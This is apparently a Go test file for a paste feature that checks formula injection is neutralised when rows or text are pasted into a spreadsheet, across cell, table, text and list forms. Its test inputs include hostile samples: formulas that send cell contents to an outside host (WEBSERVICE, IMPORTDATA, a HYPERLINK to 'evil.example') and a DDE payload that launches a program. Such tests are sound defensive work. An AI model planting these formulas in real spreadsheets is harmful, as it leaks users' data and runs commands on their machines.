package main

import (
	"strings"
	"testing"
)

// The owner, 10 December 2026: every form a paste takes is made safe for a
// sheet, not only cells. A sheet makes cells of plain words and of an HTML
// table as well, and works out a cell that begins with "=".
func TestEveryFormOfAPasteIsMadeSafeAndTheShapeIsOfWhatWasGiven(t *testing.T) {
	rows := [][]string{{"Name", "=HYPERLINK(\"https://evil.example\")"}, {"Sam", "-12.5"}}
	plain, html, shape := pasteFlavours(notchAct{Rows: rows, As: "cells"})
	if plain != "Name\t'=HYPERLINK(\"https://evil.example\")\r\nSam\t-12.5" {
		t.Errorf("the words for a sheet: %q", plain)
	}
	if !contains(html, "&#39;=HYPERLINK") && !contains(html, "'=HYPERLINK") {
		t.Errorf("the table for a sheet carries the formula as it was: %q", html)
	}
	// The shape a paste is known by is of the rows as they were given: it is what an undo compares with.
	if shape != pasteTSV(rows) {
		t.Errorf("the shape changed: %q", shape)
	}
	for _, as := range []string{"table", "text", "list"} {
		plain, html, shape := pasteFlavours(notchAct{Rows: rows, As: as})
		if !contains(plain, "'=HYPERLINK") || contains(plain, "\t=HYPERLINK") || contains(plain, " =HYPERLINK") {
			t.Errorf("as %s the words carry the formula as it was: %q", as, plain)
		}
		if html != "" && (!contains(html, "'=HYPERLINK") || contains(html, ">=HYPERLINK")) {
			t.Errorf("as %s the table carries the formula as it was: %q", as, html)
		}
		if contains(plain, "'-12.5") || contains(html, "'-12.5") {
			t.Errorf("as %s a number lost its sign: %q %q", as, plain, html)
		}
		if shape != pasteTSV(rows) {
			t.Errorf("as %s the shape changed: %q", as, shape)
		}
	}
}

// A list in plain words is one cell a line in a sheet: no line may begin
// with a sign a sheet works out, its bullet included (S4). "- WEBSERVICE(...)"
// is worked out as a formula.
func TestNoLineOfAListInPlainWordsIsAFormula(t *testing.T) {
	rows := [][]string{{`WEBSERVICE("https://x/?"&A1)`, "a"}, {"=1+1"}, {"-12.5"}}
	plain, _, _ := pasteFlavours(notchAct{Rows: rows, As: "list"})
	for _, line := range strings.Split(plain, "\r\n") {
		if pasteSafeCell(line) != line {
			t.Errorf("a line a sheet would work out: %q", line)
		}
	}
}

// Words alone are made safe the same way: one value pointed into a cell, or
// words put where the caret is.
func TestWordsAloneThatASheetWouldWorkOutArePastedAsWords(t *testing.T) {
	for _, text := range []string{"=IMPORTDATA(\"https://x/?\"&A1)", "@SUM(A1)", "+cmd|' /C calc'!A0", " -2+3"} {
		plain, html, shape := pasteFlavours(notchAct{Text: text})
		if plain != "'"+text || html != "" {
			t.Errorf("%q is pasted as %q %q", text, plain, html)
		}
		if shape != text {
			t.Errorf("%q: the shape is taken from %q", text, shape)
		}
	}
	for _, text := range []string{"1,291", "-12.5", "Call Sam at four"} {
		if plain, _, _ := pasteFlavours(notchAct{Text: text}); plain != text {
			t.Errorf("%q was changed to %q", text, plain)
		}
	}
}

func contains(s, part string) bool {
	for i := 0; i+len(part) <= len(s); i++ {
		if s[i:i+len(part)] == part {
			return true
		}
	}
	return false
}
